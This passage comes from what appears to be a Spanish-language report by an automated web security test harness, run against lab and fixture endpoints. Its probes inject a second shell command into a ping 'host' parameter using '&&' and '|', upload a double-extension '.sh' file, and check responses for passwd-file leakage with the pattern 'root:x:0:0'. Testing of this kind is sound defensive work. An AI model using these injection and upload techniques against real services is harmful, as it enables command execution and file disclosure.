- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=404 ms=1.07 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 404 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=404 ms=1.86 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 404 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=404 ms=1.98 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 404 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 17. XT-B-L2-03-500-traceback
- Nombre: [B] 500-traceback
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-500-traceback | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 500 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=500 ms=0.99 control=CONTROL_FALLIDO canario=None
    - Evidencia: Traceback (most recent call last):
  File "app.py", line 3, in <module>
ValueError: boom
    - Nota: Código HTTP recibido 500 no coincide con esperado [400, 403, 404]
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 500 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=500 ms=2.43 control=CONTROL_FALLIDO canario=None
    - Evidencia: Traceback (most recent call last):
  File "app.py", line 3, in <module>
ValueError: boom
    - Nota: Código HTTP recibido 500 no coincide con esperado [400, 403, 404]
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 500 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=500 ms=2.01 control=CONTROL_FALLIDO canario=None
    - Evidencia: Traceback (most recent call last):
  File "app.py", line 3, in <module>
ValueError: boom
    - Nota: Código HTTP recibido 500 no coincide con esperado [400, 403, 404]

## 18. XT-B-L2-04-200-empty-body
- Nombre: [B] 200-empty-body
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-200-empty | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=1.06 control=CONTROL_FALLIDO canario=None
    - Evidencia: 
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=1.69 control=CONTROL_FALLIDO canario=None
    - Evidencia: 
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]
  - Intento p: HTTP=200 ms=1.7 control=CONTROL_FALLIDO canario=None
    - Evidencia: 
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]

## 19. XT-B-L2-05-200-passwd-leak
- Nombre: [B] 200-passwd-leak
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-200-passwd-leak | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=1.18 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:</pre
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=1.7 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:</pre
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.06 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:</pre
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'

## 20. XT-B-L2-06-200-1mb-body-leak
- Nombre: [B] 200-1mb-body-leak
- Nivel: L2 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l2-200-huge-leak | Método del caso: GET
- Regla: Entrada de ruta no debe leer archivos
- Criterios: {"expected_http_status": [400, 403, 404], "forbidden_content_patterns": ["root:x:0:0"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=2.85 control=CONTROL_FALLIDO canario=None
    - Evidencia: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
root:x:0:0:root:/root:/bin/bash
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=3.98 control=CONTROL_FALLIDO canario=None
    - Evidencia: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
root:x:0:0:root:/root:/bin/bash
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'
  - Intento p: HTTP=200 ms=5.27 control=CONTROL_FALLIDO canario=None
    - Evidencia: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
root:x:0:0:root:/root:/bin/bash
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 403, 404]; Patrón prohibido detectado en respuesta: 'root:x:0:0'

## 21. XT-A-L3-01-ping-valid-ip
- Nombre: [A] ping-valid-ip
- Nivel: L3 | Grupo: lab | CWE: CWE-78 | Fuente: HTTP_RESPONSE
- Endpoint: /ping | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [200], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "127.0.0.1"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1008.06 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1018.95 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1013.31 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 22. XT-A-L3-02-ping-and-delim
- Nombre: [A] ping-and-delim
- Nivel: L3 | Grupo: lab | CWE: CWE-78 | Fuente: HTTP_RESPONSE
- Endpoint: /ping | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "127.0.0.1 && echo qa_benign_marker"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1024.36 control=CONTROL_FALLIDO canario=None
    - Evidencia: g/max/mdev = 0.029/0.034/0.039/0.005 ms
qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1024.79 control=CONTROL_FALLIDO canario=None
    - Evidencia: g/max/mdev = 0.042/0.065/0.088/0.023 ms
qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1024.61 control=CONTROL_FALLIDO canario=None
    - Evidencia: g/max/mdev = 0.022/0.040/0.058/0.018 ms
qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'

## 23. XT-A-L3-03-ping-pipe-delim
- Nombre: [A] ping-pipe-delim
- Nivel: L3 | Grupo: lab | CWE: CWE-78 | Fuente: HTTP_RESPONSE
- Endpoint: /ping | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "127.0.0.1 | echo qa_benign_marker"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1023.83 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1024.55 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1023.39 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>qa_benign_marker
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'

## 24. XT-A-L3-04-ping-empty-host
- Nombre: [A] ping-empty-host
- Nivel: L3 | Grupo: lab | CWE: CWE-78 | Fuente: HTTP_RESPONSE
- Endpoint: /ping | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": ""}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]
  - Intento p: HTTP=200 ms=4.8 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>ping: usage error: Destination address required
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]
  - Intento p: HTTP=200 ms=8.5 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>ping: usage error: Destination address required
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]
  - Intento p: HTTP=200 ms=5.01 control=CONTROL_FALLIDO canario=None
    - Evidencia: <pre>ping: usage error: Destination address required
</pre>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]

## 25. XT-A-L3-05-upload-txt
- Nombre: [A] upload-txt
- Nivel: L3 | Grupo: lab | CWE: CWE-434 | Fuente: HTTP_RESPONSE
- Endpoint: /upload | Método del caso: POST
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [200, 201], "forbidden_content_patterns": ["error"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "upload_file": {"field_name": "file", "filename": "qa_ok.txt", "content": "hola\n", "mime": "text/plain"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=42.81 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=45.94 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=47.29 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 26. XT-A-L3-06-upload-double-ext
- Nombre: [A] upload-double-ext
- Nivel: L3 | Grupo: lab | CWE: CWE-434 | Fuente: HTTP_RESPONSE
- Endpoint: /upload | Método del caso: POST
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 415, 422], "forbidden_content_patterns": ["/uploads/qa_"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "upload_file": {"field_name": "file", "filename": "qa_doc.txt.sh", "content": "echo 1\n", "mime": "text/plain"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'
  - Intento p: HTTP=200 ms=44.83 control=CONTROL_FALLIDO canario=None
    - Evidencia: <p>â Archivo subido: /uploads/qa_doc.txt.sh</p>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'
  - Intento p: HTTP=200 ms=48.58 control=CONTROL_FALLIDO canario=None
    - Evidencia: <p>â Archivo subido: /uploads/qa_doc.txt.sh</p>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'
  - Intento p: HTTP=200 ms=46.86 control=CONTROL_FALLIDO canario=None
    - Evidencia: <p>â Archivo subido: /uploads/qa_doc.txt.sh</p>
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_'

## 27. XT-B-L3-01-400-invalid-ip
- Nombre: [B] 400-invalid-ip
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-400-invalid-ip | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "qa_benign_marker"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.34 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.9 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.56 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 28. XT-B-L3-02-422-json
- Nombre: [B] 422-json
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-422-json | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "x"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=422 ms=1.1 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 422 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=422 ms=1.51 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 422 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=422 ms=1.49 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 422 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 29. XT-B-L3-03-200-marker-executed
- Nombre: [B] 200-marker-executed
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-200-marker-exec | Método del caso: GET
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "params": {"host": "x"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1.72 control=CONTROL_FALLIDO canario=None
    - Evidencia: PING ok
qa_benign_marker
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1.27 control=CONTROL_FALLIDO canario=None
    - Evidencia: PING ok
qa_benign_marker
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'
  - Intento p: HTTP=200 ms=1.18 control=CONTROL_FALLIDO canario=None
    - Evidencia: PING ok
qa_benign_marker
    - Nota: Código HTTP recibido 200 no coincide con esperado [400, 422]; Patrón prohibido detectado en respuesta: 'qa_benign_marker'

## 30. XT-B-L3-04-415-upload-rejected
- Nombre: [B] 415-upload-rejected
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-415-upload | Método del caso: POST
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 415, 422], "forbidden_content_patterns": ["/uploads/qa_"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "upload_file": {"field_name": "file", "filename": "qa_x.sh", "content": "echo 1\n", "mime": "text/x-sh"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=415 ms=1.4 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 415 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=415 ms=1.46 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 415 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=415 ms=1.47 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 415 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 31. XT-B-L3-05-201-upload-saved
- Nombre: [B] 201-upload-saved
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-201-upload-saved | Método del caso: POST
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 415, 422], "forbidden_content_patterns": ["/uploads/qa_test_script.sh"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
